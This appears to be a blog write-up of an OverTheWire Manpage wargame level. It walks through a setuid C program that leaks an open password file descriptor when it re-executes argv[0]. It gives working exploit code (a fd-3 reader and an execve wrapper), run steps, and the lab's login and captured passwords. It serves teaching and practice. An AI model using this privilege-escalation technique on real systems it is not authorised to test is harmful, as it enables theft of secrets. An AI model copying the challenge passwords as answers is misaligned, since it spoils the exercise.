---
title: "OverTheWire Manpage — Level 1 → 2"
description: "A step by step tutorial for OverTheWire Manpage Level 1 → 2."
pubDate: "2025-05-28"
slug: "overTheWire-Manpage-Level-1-to-2"
category: "Pwn"
series: "manpage"
seriesOrder: 2
difficulty: "Advanced"
tags: ["overthewire", "pwn", "linux", "race-condition", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/manpage/manpage2.html"
comments: true
readingTime: 2
---

## Login

Use the **manpage1** account from the previous level.

```bash
ssh manpage1@manpage.labs.overthewire.org -p 2224
# password: febiukovie
```

---

## Goal

The binary checks the password against `/etc/manpage_pass/manpage3`. If the check fails, it drops privileges and **restarts itself** with `execl(argv[0], ...)`. The bug: it never closes the opened file before restarting. Our goal is to exploit this and read the password from the still‑open file descriptor.

## Given program

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>

#define PWFILE "/etc/manpage_pass/manpage3"

int main(int argc, char *argv[])
{
    FILE *f;
    char *p;
    char pass[32];
    char buf[2];

    f = fopen(PWFILE, "r");
    fgets(pass, sizeof pass, f);
    pass[strlen(pass)-1] = '\0';

    p = getpass("password: ");

    if(!strcmp(p, pass)) {
        system("sh");
        exit(0);
    }

    setuid(getuid());

    if(!argv[1]) {
        argv[1] = buf;
        buf[0] = '\0';
    }

    if(argv[1][0]++ >= 2) exit(0);

    argv[1][1] = '\0';
    execl(argv[0], argv[0], argv[1], 0);
    return 0;
}
```

## Approach

1. Notice the **file is never closed**, so the file descriptor is inherited by the next process.
2. The restart executes `argv[0]`. If we control `argv[0]`, we can make it execute our **helper binary**.
3. That helper binary can read fd `3` (stdin=0, stdout=1, stderr=2 → next fd is 3) to extract the password.

## Helper: read password from fd 3

```c
// pwn.c
#include <fcntl.h>
#include <unistd.h>
#include <sys/stat.h>
#include <string.h>
#include <stdlib.h>
#include <stdio.h>

int main(){
    char pass[32];
    if(lseek(3, 0, SEEK_SET) == -1){ puts("lseek error"); return -1; }
    if(read(3, pass, sizeof(pass)) == -1){ puts("read error"); return -1; }
    pass[strlen(pass)-1] = '\0';
    printf("Got the password %s\n", pass);
}
```

## Wrapper: run target with `argv[0] = ./pwn`

```c
// wrap.c
#include <unistd.h>
#include <signal.h>
#include <string.h>

int main(){
    char* argv[] = {"./pwn", NULL};
    char* envp[] = { NULL };
    execve("/manpage/manpage2", argv, envp);
    return 0;
}
```

## Exploit Steps

```bash
cc -o pwn pwn.c
cc -o wrap wrap.c

./wrap
# When prompted for "password:", type anything
# Program fails, restarts, executes ./pwn which inherits fd 3 and prints password
```

Output:

```
Got the password ailaifeipu
```

Now we can use this password to SSH into the next level.

### Why this works

* File descriptors remain open across `exec` unless explicitly closed.
* The program calls `execl(argv[0], ...)`. Since we force `argv[0] = ./pwn`, it runs our helper instead.
* Our helper seeks and reads fd 3 to extract the secret.

## Troubleshooting quick tips

* Ensure `./pwn` exists and is executable in the working directory.
* Trigger the failure path by entering a wrong password once.
* Use `strace -f ./wrap` to confirm fd 3 is inherited if nothing prints.

---

**Congrats 🎉** You’re now through **Level 1 → 2** — time to keep going for **Level 2 → 3**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
